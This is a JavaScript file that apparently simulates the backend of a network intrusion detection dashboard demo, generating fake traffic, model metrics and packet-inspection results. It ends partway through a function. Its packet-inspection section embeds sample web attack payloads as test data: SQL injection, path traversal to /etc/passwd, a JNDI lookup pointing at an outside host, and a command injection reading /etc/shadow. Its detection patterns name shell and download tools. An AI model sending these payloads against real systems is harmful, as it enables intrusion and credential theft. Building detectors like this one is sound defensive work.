/* NetSentinel hosted demo: an in-browser stand-in for the FastAPI backend.
   Active only when window.NS_DEMO is set (the static build does this) or the page is opened with ?demo.
   It answers the same routes with the same shapes, generating randomized traffic so every visit differs.
   The model figures under Settings are the real held-out results of the bundled synthetic-profile model. */
(()=>{'use strict';
if(!(window.NS_DEMO||new URLSearchParams(location.search).has('demo')))return;
const R=Math.random,ri=(a,b)=>Math.floor(a+R()*(b-a+1)),rf=(a,b)=>a+R()*(b-a),pick=a=>a[Math.floor(R()*a.length)],now=()=>Date.now()/1000;
const hx=n=>Array.from({length:n},()=>'0123456789abcdef'[ri(0,15)]).join(''),sleep=ms=>new Promise(r=>setTimeout(r,ms)),clone=o=>JSON.parse(JSON.stringify(o));
const fail=m=>{throw new Error(m)};

/* ---------- model (real metrics of the bundled synthetic model) ---------- */
let MODEL={"status":"READY","model_version":"HistGradientBoosting-20261115-134442-4eb453f9","algorithm":"HistGradientBoosting","trained_at":"20261115-134442","profile":"synthetic","threshold":0.05,"target_fpr":0.02,"classes":["botnet","brute_force","dos","normal","port_scan"],"candidates":[{"model":"RandomForest","variant":0,"val_macro_f1":0.9908,"val_fpr_at_threshold":0.0185,"val_fnr_at_threshold":0.0,"threshold":0.17,"fit_seconds":1.0},{"model":"RandomForest","variant":1,"val_macro_f1":0.9918,"val_fpr_at_threshold":0.0185,"val_fnr_at_threshold":0.0,"threshold":0.19,"fit_seconds":0.94},{"model":"ExtraTrees","variant":0,"val_macro_f1":0.9939,"val_fpr_at_threshold":0.0198,"val_fnr_at_threshold":0.0,"threshold":0.18,"fit_seconds":0.65},{"model":"ExtraTrees","variant":1,"val_macro_f1":0.9879,"val_fpr_at_threshold":0.0185,"val_fnr_at_threshold":0.0,"threshold":0.45,"fit_seconds":0.62},{"model":"HistGradientBoosting","variant":0,"val_macro_f1":0.996,"val_fpr_at_threshold":0.0053,"val_fnr_at_threshold":0.0,"threshold":0.05,"fit_seconds":4.28},{"model":"HistGradientBoosting","variant":1,"val_macro_f1":0.9971,"val_fpr_at_threshold":0.0053,"val_fnr_at_threshold":0.0,"threshold":0.05,"fit_seconds":3.0},{"model":"LogisticRegression","variant":0,"val_macro_f1":0.9686,"val_fpr_at_threshold":0.0198,"val_fnr_at_threshold":0.0045,"threshold":0.83,"fit_seconds":0.13}],"selected":{"model":"HistGradientBoosting","variant":1,"val_macro_f1":0.9971,"val_fpr_at_threshold":0.0053,"val_fnr_at_threshold":0.0,"threshold":0.05,"fit_seconds":3.0},"metrics":{"per_class":{"botnet":{"precision":0.9907407407407407,"recall":1.0,"f1-score":0.9953488372093023,"support":107.0},"brute_force":{"precision":0.9473684210526315,"recall":1.0,"f1-score":0.972972972972973,"support":108.0},"dos":{"precision":1.0,"recall":1.0,"f1-score":1.0,"support":114.0},"normal":{"precision":1.0,"recall":0.9907529722589168,"f1-score":0.9953550099535501,"support":757.0},"port_scan":{"precision":1.0,"recall":1.0,"f1-score":1.0,"support":114.0},"accuracy":0.9941666666666666,"macro avg":{"precision":0.9876218323586745,"recall":0.9981505944517833,"f1-score":0.9927353640271651,"support":1200.0},"weighted avg":{"precision":0.9944375406107863,"recall":0.9941666666666666,"f1-score":0.994222624331095,"support":1200.0}},"labels":["botnet","brute_force","dos","normal","port_scan"],"confusion_matrix":[[107,0,0,0,0],[0,108,0,0,0],[0,0,114,0,0],[1,6,0,750,0],[0,0,0,0,114]],"binary_at_threshold":{"threshold":0.05,"false_positive_rate":0.009247027741083224,"false_negative_rate":0.0},"threshold_comparison":[{"threshold":0.2,"fpr":0.0066050198150594455,"fnr":0.0},{"threshold":0.3,"fpr":0.005284015852047556,"fnr":0.0},{"threshold":0.4,"fpr":0.003963011889035667,"fnr":0.0},{"threshold":0.5,"fpr":0.003963011889035667,"fnr":0.0},{"threshold":0.6,"fpr":0.003963011889035667,"fnr":0.0},{"threshold":0.7,"fpr":0.002642007926023778,"fnr":0.0},{"threshold":0.8,"fpr":0.001321003963011889,"fnr":0.0}],"test_rows":1200,"roc_auc_nonnormal":1.0,"pr_auc_nonnormal":1.0,"isolation_forest_roc_auc_nonnormal":0.7309028450787383},"smote":"not used","data_origin":["SYNTHETIC"],"split_sizes":{"train":3600,"val":1200,"test":1200},"probability_calibrated":false,"limitations":"Metrics describe the held-out split of the supplied dataset only. Dataset shift, new attack types and encrypted traffic can degrade real-world performance. Probabilities are uncalibrated model scores.","feature_importance":{"duration":0.025029797377830714,"total_packets":0.004767580452920019,"total_bytes":0.005363528009535051,"fwd_packets":0.0,"bwd_packets":0.005959475566150084,"mean_pkt_len":0.47914183551847467,"pkt_rate":0.0,"byte_rate":0.0,"mean_iat":0.0,"syn_count":0.20560190703218134,"fin_count":0.05601907032181167,"rst_count":0.0,"psh_count":0.036948748510131045,"ack_count":0.0,"dst_port":0.17938021454112046,"protocol_num":0.0017878426698448584},"features":["duration","total_packets","total_bytes","fwd_packets","bwd_packets","mean_pkt_len","pkt_rate","byte_rate","mean_iat","syn_count","fin_count","rst_count","psh_count","ack_count","dst_port","protocol_num"],"families":{"RandomForest":{"model":"RandomForest","variant":1,"val_macro_f1":0.9918,"val_fpr_at_threshold":0.0185,"val_fnr_at_threshold":0.0,"threshold":0.19,"fit_seconds":0.94,"test_fpr":0.017173051519154558,"test_fnr":0.0,"test_roc_auc":1.0},"ExtraTrees":{"model":"ExtraTrees","variant":0,"val_macro_f1":0.9939,"val_fpr_at_threshold":0.0198,"val_fnr_at_threshold":0.0,"threshold":0.18,"fit_seconds":0.65,"test_fpr":0.019815059445178335,"test_fnr":0.0,"test_roc_auc":0.9999910541492347},"HistGradientBoosting":{"model":"HistGradientBoosting","variant":1,"val_macro_f1":0.9971,"val_fpr_at_threshold":0.0053,"val_fnr_at_threshold":0.0,"threshold":0.05,"fit_seconds":3.0,"test_fpr":0.009247027741083224,"test_fnr":0.0,"test_roc_auc":1.0},"LogisticRegression":{"model":"LogisticRegression","variant":0,"val_macro_f1":0.9686,"val_fpr_at_threshold":0.0198,"val_fnr_at_threshold":0.0045,"threshold":0.83,"fit_seconds":0.13,"test_fpr":0.021136063408190225,"test_fnr":0.002257336343115124,"test_roc_auc":0.9973043169693844}},"test_size":0.2,"active_family":"HistGradientBoosting","active_threshold":0.05};
const stamp=d=>d.toISOString().replace(/[-:T]/g,'').slice(0,8)+'-'+d.toISOString().replace(/[-:T]/g,'').slice(8,14);
function restampModel(d){const t=stamp(d);MODEL.trained_at=t;MODEL.model_version=MODEL.algorithm+'-'+t+'-'+hx(8)}
restampModel(new Date(Date.now()-ri(3,60)*3600e3));
const FAM=MODEL.families||{},IMP=MODEL.feature_importance||{};
const NORM={duration:[2.1,4],total_packets:[48,60],total_bytes:[28000,45000],fwd_packets:[24,30],bwd_packets:[24,32],mean_pkt_len:[555.1,222.6],pkt_rate:[40,55],byte_rate:[21000,30000],mean_iat:[.06,.12],syn_count:[1,1],fin_count:[.59,.49],rst_count:[.05,.3],psh_count:[7.3,10.5],ack_count:[40,55],dst_port:[1864,2764],protocol_num:[7.2,3.6]};

/* ---------- state ---------- */
const S={thr:MODEL.threshold,cal:MODEL.threshold,over:false,guard:'drop',cks:true,rules:true,resp:'ALERT_ONLY',family:MODEL.algorithm,profile:'synthetic'};
let idSeq=ri(1400,9200),gSeq=0,events=[],details=new Map(),subs=new Set(),jobs={},audit=[],quar=[];
let intel=[{ip:'192.0.2.'+ri(60,69),kind:'malicious',reason:'Synthetic watchlist entry: brute-force history (TEST-NET-1 documentation address)',origin:'SYNTHETIC',ts:now()-ri(4000,90000)},
 {ip:'198.51.100.'+ri(20,29),kind:'suspicious',reason:'Synthetic watchlist entry: scanning history (TEST-NET-2 documentation address)',origin:'SYNTHETIC',ts:now()-ri(4000,90000)},
 {ip:'10.0.1.10',kind:'allow',reason:'Synthetic allow-list entry: internal web server',origin:'SYNTHETIC',ts:now()-ri(4000,90000)}];
const blank=()=>({flows:0,packets:0,Normal:0,Suspicious:0,Attack:0,alerts:0,unscored:0,byCat:{DoS:0,'Port Scan':0,'Brute Force':0,Malformed:0,Other:0},hist:new Map(),lastSrc:null,lastTs:0,validated:0});
const gblank=()=>({inspected:0,passed:0,rejected:0,flagged:0,blocked:0,byPart:{Header:0,Payload:0,Tail:0},byRule:{},log:[]});
let T=blank(),G=gblank();
const IFACES=['eth0 (demo sensor)','wlan0 (demo sensor)'];
let cap={state:'RUNNING',interface:IFACES[0],session_id:hx(12),error:null,mode_label:'LIVE CAPTURE',packets_seen:0,dropped_queue_full:0,flows_emitted:0,queue_depth:0};
const log=(actor,action,detail)=>{audit.unshift({id:audit.length+1,ts:now(),actor,action,detail:JSON.stringify(detail||{})});if(audit.length>400)audit.pop()};

/* ---------- hosts ---------- */
const CLI=Array.from({length:ri(14,26)},()=>'10.0.0.'+ri(2,90)),SRV=['10.0.1.10','10.0.1.20','10.0.1.25','10.0.1.33','10.0.1.53'];
const ext=()=>pick(['192.0.2.','198.51.100.','203.0.113.'])+ri(2,250);
const ATK={};const atkSrc=k=>ATK[k]||(ATK[k]=k==='brute_force'&&R()<.5?intel[0].ip:ext());

/* ---------- flow generator ---------- */
const GUESS={dos:'SYN flood',port_scan:'Port scan',brute_force:'SSH brute force',botnet:'Botnet beacon'},CAT={dos:'DoS',port_scan:'Port Scan',brute_force:'Brute Force'},WT={dos:1,port_scan:.8,brute_force:.9,botnet:.95};
function feat(kind,o){let port,proto='TCP',pk,len,dur,syn=1,fin=ri(0,1),rst=0,psh;
 if(kind==='dos'){port=pick([80,443,25,53]);pk=ri(140,520);syn=Math.round(pk*rf(.82,.93));len=rf(40,100);dur=rf(.6,4);rst=ri(5,14);fin=0;psh=ri(8,30)}
 else if(kind==='port_scan'){port=ri(1,10240);pk=ri(1,3);len=rf(40,60);dur=rf(.001,.05);rst=ri(0,1);fin=0;psh=0}
 else if(kind==='brute_force'){port=22;pk=ri(8,22);len=rf(150,230);dur=rf(.6,2.2);syn=ri(1,3);psh=ri(2,6)}
 else if(kind==='botnet'){port=pick([6667,8443,4444,1337]);pk=ri(4,10);len=rf(90,160);dur=rf(.2,1);psh=ri(1,3)}
 else if(kind==='exfiltration'){port=pick([22,443]);pk=ri(180,420);len=rf(1250,1420);dur=rf(12,40);psh=ri(40,90)}
 else{port=pick([443,443,443,443,80,80,53,993,22,8080,3306,25,5432]);if(port===53){proto='UDP';syn=0;fin=0}pk=port===53?ri(2,6):ri(6,180);len=rf(180,1100);dur=port===53?rf(.01,.2):rf(.05,6);psh=ri(1,Math.max(2,pk>>2))}
 if(o&&o.port!=null)port=o.port;if(o&&o.proto){proto=o.proto;if(proto==='UDP'){syn=0;fin=0;rst=0}}
 const bytes=pk*len,fwd=Math.max(1,Math.round(pk*(kind==='dos'?.92:rf(.42,.6))));
 return{duration:dur,total_packets:pk,total_bytes:bytes,fwd_packets:fwd,bwd_packets:pk-fwd,mean_pkt_len:len,pkt_rate:pk/dur,byte_rate:bytes/dur,mean_iat:dur/pk,syn_count:syn,fin_count:fin,rst_count:rst,psh_count:psh,ack_count:proto==='UDP'?0:Math.round(pk*rf(.3,.95)),dst_port:port,protocol_num:proto==='UDP'?17:6,_proto:proto}}
function decide(p,ifN){if(p>=S.thr)return p>=.8?'Attack':'Suspicious';return ifN>=.8?'Suspicious':'Normal'}
function mkFlow(kind,o){o=o||{};const f=feat(kind,o),proto=f._proto;delete f._proto;const atk=GUESS[kind];
 let p,ifN;
 if(atk){p=1-Math.pow(R(),3)*.05;ifN=kind==='dos'?rf(.65,.86):kind==='brute_force'?rf(.03,.3):rf(.3,.7)}
 else if(kind==='exfiltration'){p=Math.pow(R(),4)*.01;ifN=rf(.84,.97)}
 else{p=R()<.012?rf(.07,.45):Math.pow(R(),7)*.04;ifN=rf(.28,.66)}
 const status=decide(p,ifN),like=atk?kind:pick(['brute_force','botnet','port_scan','dos']),rest=(1-(atk?p:1-p))/4,cp={botnet:rest,brute_force:rest,dos:rest,port_scan:rest,normal:1-p};
 if(atk)cp[kind]=p*.9999;else cp[like]=p*.7+rest;
 let rule=null;
 if(S.rules&&status!=='Normal'){if(kind==='dos')rule={guess:'SYN flood',text:`SYN flood signature: ${f.syn_count} SYNs in one flow`};
  else if(kind==='port_scan'&&o.burst>5)rule={guess:'Port scan',text:`Port scan signature: ${o.burst} ports probed by one source in 10 s`};
  else if(kind==='brute_force'&&o.burst>4)rule={guess:'SSH brute force',text:`SSH brute force signature: ${o.burst} short SSH sessions from one source in 10 s`}}
 const guess=status==='Normal'?'Normal':atk||'Unknown anomaly',sev=status==='Attack'?(p>=.95||rule?'High':'Medium'):status==='Suspicious'?(p>=S.thr?'Medium':'Low'):'Low',risk=(WT[kind]||.6)*p;
 const src=o.src||(atk||kind==='exfiltration'?atkSrc(kind):pick(CLI)),dst=o.dst||(kind==='dos'?(ATK._dosT||(ATK._dosT=pick(SRV))):pick(SRV)),ts=o.ts||now();
 const P=p.toFixed(2),reason=status==='Attack'?`Strong behavioural evidence (P=${P}); payload validation unavailable, so the decision rests on behaviour alone.${rule?' Signature rule matched: '+rule.text+'.':''}`
  :status==='Suspicious'?(p>=S.thr?`P(non-normal)=${P} is above the alert threshold ${S.thr.toFixed(2)} but below the strong-evidence level; held for review.`:'Unusual flow pattern not matching any trained class (Isolation Forest). Validation unavailable.')
  :`P(non-normal)=${p.toFixed(3)} below the uncertain band; behaviour normal, payload inspection not needed.`;
 const ex=Object.keys(NORM).map(k=>({feature:k,value:f[k],normal_mean:NORM[k][0],z:(f[k]-NORM[k][0])/NORM[k][1],weight:IMP[k]||0})).sort((a,b)=>Math.abs(b.z)*(b.weight+.02)-Math.abs(a.z)*(a.weight+.02)).slice(0,5);
 const it=intel.find(x=>x.ip===src),prev=events.filter(e=>e.src===src&&e.status!=='Normal');
 let response={action:'NONE',mode:S.resp,real_action_executed:false,status:'NO_ACTION',reason:'No action needed.'};
 if(status!=='Normal'){if(S.resp==='MONITOR_ONLY')response={action:'NONE',mode:S.resp,real_action_executed:false,status:'MONITORED',reason:'Monitor only: recorded, no alert raised.'};
  else if(S.resp==='SIMULATED_QUARANTINE'&&status==='Attack'){response={action:'SIMULATED_QUARANTINE',mode:S.resp,real_action_executed:false,status:'SIMULATED',reason:'Source marked quarantined in the registry (simulation); no traffic affected.'};setQuar(src,'Automatic: '+guess,'QUARANTINED')}
  else if(S.resp==='AUTHORIZED_ENFORCEMENT')response={action:'ALERT',mode:S.resp,real_action_executed:false,status:'ENFORCEMENT_UNAVAILABLE',reason:'No enforcer is registered; alert raised instead. No traffic affected.'};
  else response={action:'ALERT',mode:S.resp,real_action_executed:false,status:'ALERT_RAISED',reason:'Alert raised for analyst review; no traffic affected.'}}
 const e={kind:'flow',event_key:hx(40),ts,source:o.source||'LIVE_CAPTURE',decision:status==='Attack'?'MALICIOUS':status.toUpperCase(),status,reason,guess,sev,src,dst,sport:ri(1025,65000),port:f.dst_port,proto,pkts:f.total_packets,bytes:f.total_bytes,dur:f.duration,syn:f.syn_count,rst:f.rst_count,
  label:o.synthetic?kind:null,synthetic:!!o.synthetic,alert:status!=='Normal',r:{p,ifN,risk,fused:p,thr:S.thr,rule,classProbs:cp,likely:like},explanation:ex,
  validation:{validation_status:status==='Normal'?'NOT_REQUIRED':'UNAVAILABLE',protocol:'unknown',integrity_check_performed:false,integrity_check_result:null,authorization_context_available:false,reason:status==='Normal'?'Behaviour normal; payload validation not invoked.':'No payload or protocol hint available (flow records carry no payload).'},
  response,intel:it?{kind:it.kind,reason:it.reason,origin:it.origin}:null,history:prev.length?{events:prev.length,attack:prev.filter(x=>x.status==='Attack').length,suspicious:prev.filter(x=>x.status==='Suspicious').length,first_seen:prev[0].ts,last_seen:prev[prev.length-1].ts}:null,
  model:{version:MODEL.model_version,family:S.family,profile:S.profile,calibrated:false},id:++idSeq};
 details.set(e.id,f);record(e,kind);return e}
function record(e,kind){events.push(e);if(events.length>1500)details.delete(events.shift().id);
 T.flows++;T.packets+=e.pkts;T[e.status]++;if(e.status!=='Normal'){T.alerts++;T.validated++;if(e.status==='Attack')T.byCat[CAT[kind]||'Other']++}
 const b=Math.floor(e.ts/5),h=T.hist.get(b)||{Normal:0,Suspicious:0,Attack:0};h[e.status]++;T.hist.set(b,h);if(T.hist.size>120)T.hist.delete(T.hist.keys().next().value);
 T.lastSrc=e.source;T.lastTs=e.ts;if(!e._nog){G.inspected+=e.pkts;G.passed+=e.pkts}
 if(e.status==='Attack'&&R()<.25)log('system','event_decision',{event_key:e.event_key,decision:e.decision,source:e.source,response:e.response.action})}
function setQuar(ip,reason,status){const q=quar.find(x=>x.src_ip===ip);if(q){q.status=status;q.reason=reason;q.ts=now()}else quar.unshift({src_ip:ip,status,simulated:true,reason,ts:now()})}

/* ---------- Packet Guard ---------- */
const LAB=[['clean','Clean packet (no fault)',null],['ttl0','TTL is zero','Header'],['land','Source equals destination','Header'],['xmas','Xmas-scan TCP flags','Header'],['null-scan','NULL-scan TCP flags','Header'],['bad-ip-checksum','Wrong IP checksum','Header'],['bad-tcp-checksum','Wrong TCP checksum','Header'],['sqli','SQL injection in payload','Payload'],['traversal','Path traversal in payload','Payload'],['log4j','JNDI lookup in payload','Payload'],['cmdinj','Shell command in payload','Payload'],['trailer','Hidden bytes after the packet','Tail'],['truncated','Packet cut short','Tail']];
const PAY={sqli:"GET /item?id=1' OR '1'='1' UNION SELECT user,pass FROM users-- HTTP/1.1\r\nHost: shop.example\r\n\r\n",traversal:'GET /../../../../etc/passwd HTTP/1.1\r\nHost: files.example\r\n\r\n',log4j:'GET / HTTP/1.1\r\nHost: app.example\r\nUser-Agent: ${jndi:ldap://203.0.113.9/a}\r\n\r\n',cmdinj:'GET /ping?host=10.0.1.1;cat /etc/shadow HTTP/1.1\r\nHost: tools.example\r\n\r\n'};
const ipb=s=>s.split('.').map(Number),w16=(a,i,v)=>{a[i]=v>>8&255;a[i+1]=v&255};
function csum(a,s,n){let t=0;for(let i=s;i<s+n;i+=2)t+=(a[i]<<8)|(a[i+1]||0);while(t>>16)t=(t&65535)+(t>>16);return~t&65535}
function mkPkt(src,dst,sport,dport,payload,o){o=o||{};const pl=Array.from(payload,c=>c.charCodeAt(0)&255),tl=40+pl.length,a=new Array(14+tl).fill(0);
 for(let i=6;i<12;i++)a[i]=17;a[12]=8;a[14]=0x45;w16(a,16,tl);w16(a,18,ri(1,65535));a[20]=0x40;a[22]=o.ttl!=null?o.ttl:64;a[23]=6;ipb(src).forEach((v,i)=>a[26+i]=v);ipb(dst).forEach((v,i)=>a[30+i]=v);
 w16(a,24,(csum(a,14,20)+(o.badIp?ri(1,900):0))&65535);w16(a,34,sport);w16(a,36,dport);a[41]=1;a[45]=1;a[46]=0x50;a[47]=o.flags!=null?o.flags:0x18;w16(a,48,65535);w16(a,50,ri(1,65535));pl.forEach((v,i)=>a[54+i]=v);
 let out=a;if(o.cut)out=a.slice(0,a.length-o.cut);if(o.trail)out=a.concat(Array.from({length:o.trail},()=>ri(0,255)));
 return{hex:out.map(v=>v.toString(16).padStart(2,'0')).join(''),len:out.length,he:Math.min(54,out.length),pe:Math.min(14+tl,out.length),tl,ipc:(a[24]<<8)|a[25],tcpc:(a[50]<<8)|a[51]}}
function mkGuard(kind,o){o=o||{};let src=o.src||ext(),dst=pick(SRV),port=pick([80,80,443,8080]),pay='GET /'+pick(['index.html','api/health','login','static/app.js'])+' HTTP/1.1\r\nHost: www.example\r\n\r\n',po={},F=[];
 const add=(id,part,name,msg,sev)=>F.push({id,part,sev:sev||'drop',name,msg});
 if(PAY[kind])pay=PAY[kind];
 if(kind==='ttl0')po.ttl=0;if(kind==='land')src=dst;if(kind==='xmas')po.flags=0x29;if(kind==='null-scan')po.flags=0;if(kind==='bad-ip-checksum')po.badIp=1;if(kind==='trailer')po.trail=ri(6,24);if(kind==='truncated')po.cut=ri(12,30);
 const p=mkPkt(src,dst,ri(1025,65000),port,pay,po);
 if(kind==='ttl0')add('ttl','Header','TTL is zero','TTL 0: a router should already have discarded this packet');
 if(kind==='land')add('land','Header','Source equals destination','Source and destination address are the same (LAND attack)');
 if(kind==='xmas')add('tcp-flags','Header','Illegal TCP flag combination','Xmas scan: FIN, PSH and URG set together');
 if(kind==='null-scan')add('tcp-flags','Header','Illegal TCP flag combination','NULL scan: no flags set');
 if(kind==='bad-ip-checksum'&&S.cks)add('ip-checksum','Header','IP header checksum wrong',`Header says 0x${p.ipc.toString(16).padStart(4,'0')}, computed 0x${((p.ipc+65536-ri(1,900))&65535).toString(16).padStart(4,'0')}`);
 if(kind==='bad-tcp-checksum'&&S.cks)add('tcp-checksum','Header','TCP checksum wrong',`Segment says 0x${p.tcpc.toString(16).padStart(4,'0')}, computed 0x${hx(4)}`);
 if(kind==='sqli')add('sqli','Payload','SQL injection pattern','Looks like a SQL injection attempt');
 if(kind==='traversal')add('traversal','Payload','Path traversal pattern','Tries to climb out of the web root with ../');
 if(kind==='log4j')add('log4j','Payload','JNDI lookup string','Contains a ${jndi:} lookup (Log4Shell style)');
 if(kind==='cmdinj')add('cmdinj','Payload','Shell command injection','A shell separator is followed by a command');
 if(kind==='trailer')add('trailer','Tail','Extra bytes after the packet',`${po.trail} bytes follow the end of the IP packet`);
 if(kind==='truncated')add('truncated','Tail','Packet cut short',`IP header says ${p.tl} bytes but only ${p.len-14} arrived`);
 return finishGuard({src,dst,port,proto:'TCP',len:p.len,findings:F,fcs:false,he:p.he,pe:p.pe,pkt_hex:p.hex,truth:kind==='clean'?null:kind},o)}
function finishGuard(e,o){const F=e.findings,drop=F.some(x=>x.sev==='drop'),part=F.length?F[0].part:null;
 Object.assign(e,{part,drop,warn:F.some(x=>x.sev==='warn'),lab:!!o.lab,t:o.ts||now(),title:part==='Header'?'Malformed header':part==='Payload'?'Malicious payload':part==='Tail'?'Suspicious tail':'Clean packet',severity:drop?'High':'Low'});
 if(o.lab){e.action=drop?'Would be rejected':F.length?'Would raise a warning':'Passed';return e}
 e.source=o.source||'LIVE_CAPTURE';e.id=++gSeq;e.db_id=e.id;G.inspected++;
 if(!F.length||S.guard==='off'){e.action='Passed';G.passed++;return e}
 if(S.guard==='alert'||!drop){e.action='Alerted, still analysed';G.flagged++;G.passed++}
 else{e.action=S.guard==='block'?'Rejected, source blocked for 30 s':S.guard==='halt'?'Rejected, capture halted':'Rejected';G.rejected++;T.byCat.Malformed++;if(S.guard==='block')G.blocked+=ri(2,9);
  if(S.guard==='halt'&&e.source==='LIVE_CAPTURE'&&cap.state==='RUNNING'){cap.state='HALTED';cap.error='Packet Guard halted the capture: '+F[0].name}}
 for(const x of F){G.byPart[x.part]++;G.byRule[x.id]=(G.byRule[x.id]||0)+1}
 G.log.unshift(e);if(G.log.length>150)G.log.pop();T.lastSrc=e.source;T.lastTs=e.t;return e}
const FAULTS=LAB.slice(1).map(x=>x[0]);
function inspectHex(h,fcs){const s=String(h||'').replace(/0x|[^0-9a-f]/gi,'');if(s.length<2||s.length%2)fail('Paste an even number of hex digits (an Ethernet frame).');if(s.length>131072)fail('That frame is too long to inspect here.');
 const b=s.match(/../g).map(x=>parseInt(x,16)),n=b.length-(fcs?4:0),F=[],add=(id,part,name,msg,sev)=>F.push({id,part,sev:sev||'drop',name,msg});
 let he=Math.min(n,54),pe=n,src='?',dst='?',port=0,proto='?';
 if(n<34)add('short','Header','Frame too short',`Only ${n} bytes: no room for Ethernet and IP headers`);
 else{const ihl=(b[14]&15)*4,tl=(b[16]<<8)|b[17];src=b.slice(26,30).join('.');dst=b.slice(30,34).join('.');proto=b[23]===6?'TCP':b[23]===17?'UDP':b[23]===1?'ICMP':'IP '+b[23];
  if(b[14]>>4!==4)add('ip-version','Header','Not IPv4','Version field is '+(b[14]>>4));if(ihl<20)add('ip-ihl','Header','Bad IP header length',`IHL says ${ihl} bytes; the minimum is 20`);
  if(b[22]===0)add('ttl','Header','TTL is zero','TTL 0: a router should already have discarded this packet');if(src===dst)add('land','Header','Source equals destination','Source and destination address are the same (LAND attack)');
  if(S.cks&&ihl>=20&&14+ihl<=n&&csum(b,14,ihl)!==0)add('ip-checksum','Header','IP header checksum wrong','The header does not sum to zero');
  const l4=14+Math.max(ihl,20);
  if(b[23]===6){if(n<l4+20)add('tcp-short','Header','TCP header cut short',`Only ${Math.max(0,n-l4)} bytes left for the TCP header`);else{port=(b[l4+2]<<8)|b[l4+3];const fl=b[l4+13]&63;he=l4+(b[l4+12]>>4)*4;
    if(fl===0)add('tcp-flags','Header','Illegal TCP flag combination','NULL scan: no flags set');else if((fl&0x29)===0x29)add('tcp-flags','Header','Illegal TCP flag combination','Xmas scan: FIN, PSH and URG set together');else if((fl&3)===3)add('tcp-flags','Header','Illegal TCP flag combination','SYN and FIN set together');
    if(port===0)add('port-zero','Header','Port 0 used','Destination port 0 is never valid')}}
  else if(b[23]===17&&n>=l4+8){port=(b[l4+2]<<8)|b[l4+3];he=l4+8}
  pe=Math.min(14+tl,n);if(14+tl>n)add('truncated','Tail','Packet cut short',`IP header says ${tl} bytes but only ${n-14} arrived`);else if(n-(14+tl)>0&&n>60)add('trailer','Tail','Extra bytes after the packet',`${n-14-tl} bytes follow the end of the IP packet`);
  const txt=b.slice(Math.min(he,n),pe).map(c=>String.fromCharCode(c)).join('');
  if(/union\s+select|'\s*or\s*'?1'?\s*=\s*'?1|;\s*drop\s+table/i.test(txt))add('sqli','Payload','SQL injection pattern','Looks like a SQL injection attempt');
  if(/\.\.[\/\\]/.test(txt))add('traversal','Payload','Path traversal pattern','Tries to climb out of the web root with ../');if(/<script|javascript:|onerror\s*=/i.test(txt))add('xss','Payload','Script injection pattern','Contains script markup');
  if(/\$\{jndi:/i.test(txt))add('log4j','Payload','JNDI lookup string','Contains a ${jndi:} lookup (Log4Shell style)');if(/[;|&`]\s*(cat|wget|curl|nc|bash|sh|rm)\b/i.test(txt))add('cmdinj','Payload','Shell command injection','A shell separator is followed by a command');
  if(/\x90{12,}/.test(txt))add('nopsled','Payload','NOP sled (shellcode)','A long run of 0x90 bytes')}
 return finishGuard({src,dst,port,proto,len:b.length,findings:F,fcs:!!fcs,he:Math.min(he,n),pe,pkt_hex:s.toLowerCase(),truth:null},{lab:true})}

/* ---------- ambient traffic ---------- */
let burst=null,nextAtk=0;
const send=u=>{const c=clone(u);for(const f of subs)setTimeout(()=>f(clone(c)),ri(5,120))};
function tick(t,live){if(!nextAtk)nextAtk=t+rf(14,40);const out=[];
 for(let i=ri(1,4);i--;)out.push(mkFlow('normal',{ts:t-R()}));
 if(R()<.012)out.push(mkFlow('exfiltration',{ts:t}));
 if(!burst&&t>=nextAtk){const k=pick(['dos','port_scan','brute_force','botnet','port_scan','dos']);delete ATK[k];if(k==='dos')delete ATK._dosT;burst={k,until:t+rf(4,9),n:0,scanT:pick(SRV)}}
 if(burst){const k=burst.k,m=k==='dos'?ri(4,9):k==='port_scan'?ri(8,14):k==='brute_force'?ri(3,6):1;for(let i=m;i--;){burst.n++;out.push(mkFlow(k,{ts:t-R(),burst:burst.n,dst:k==='port_scan'?burst.scanT:k==='brute_force'?'10.0.1.10':undefined}))}
  if(t>=burst.until){burst=null;nextAtk=t+rf(18,55)}}
 if(R()<.07){const g=mkGuard(pick(FAULTS),{ts:t});if(live)send({kind:'guard',...g})}
 cap.packets_seen+=out.reduce((a,e)=>a+e.pkts,0);cap.flows_emitted+=out.length;cap.queue_depth=ri(0,3);
 if(live)for(const e of out)send(e)}
function seed(){const t0=now();for(let t=t0-176;t<t0;t++)tick(t,false);log('system','startup',{mode:'hosted demo',model:MODEL.model_version})}
seed();
setInterval(()=>{if(cap.state==='RUNNING')tick(now(),true)},1000);

/* ---------- views ---------- */
const settings=()=>({threshold:S.thr,calibrated_threshold:S.cal,threshold_overridden:S.over,guard_mode:S.guard,guard_checksums:S.cks,rules_enabled:S.rules,response_mode:S.resp,enforcement_enabled:false,profile:S.profile,family:S.family,families:Object.keys(FAM),
 profiles:[{profile:'synthetic',status:'READY',model_version:MODEL.model_version,algorithm:MODEL.algorithm,data_origin:['SYNTHETIC'],trained_at:MODEL.trained_at},{profile:'cicids2017',status:'MODEL NOT TRAINED'},{profile:'unsw-nb15',status:'MODEL NOT TRAINED'}],strong_probability:.8,anomaly_threshold:.8});
const gstats=()=>({inspected:G.inspected,passed:G.passed,rejected:G.rejected,flagged:G.flagged,blocked:G.blocked,byPart:{...G.byPart},byRule:{...G.byRule}});
function summary(){const hist=[];for(const[b,h]of T.hist)for(const k of['Normal','Suspicious','Attack'])if(h[k])hist.push([b,k,h[k]]);
 return{flows:T.flows,packets:Math.round(T.packets),Normal:T.Normal,Suspicious:T.Suspicious,Attack:T.Attack,alerts:T.alerts,unscored:T.unscored,hist,last_source:T.lastSrc,last_ts:T.lastTs,now:now(),byCat:{...T.byCat},guard:{...gstats(),mode:S.guard},guard_total_logged:G.log.length,capture:{...cap}}}
function metrics(){const bd={},bs={},tt={};for(const e of events){bd[e.decision]=(bd[e.decision]||0)+1;bs[e.source]=(bs[e.source]||0)+1;const k=e.src+'>'+e.dst;tt[k]=(tt[k]||0)+1}
 return{total_events:events.length,by_decision:bd,by_source:bs,open_incidents:T.alerts,validated_events:T.validated,top_talkers:Object.entries(tt).sort((a,b)=>b[1]-a[1]).slice(0,8).map(([k,n])=>({src_ip:k.split('>')[0],dst_ip:k.split('>')[1],n}))}}
const modelInfo=()=>({...MODEL,active_family:S.family,active_threshold:S.thr,threshold:S.cal});
function compare(f){const pk=f.total_packets||1,dos=f.syn_count/pk>.5&&pk>50,brute=f.dst_port===22&&pk<30&&f.mean_pkt_len<260&&f.duration<3,scan=pk<=3&&f.mean_pkt_len<70,bot=[6667,8443,4444,1337].includes(f.dst_port)&&pk<12,atk=dos||brute||scan||bot;
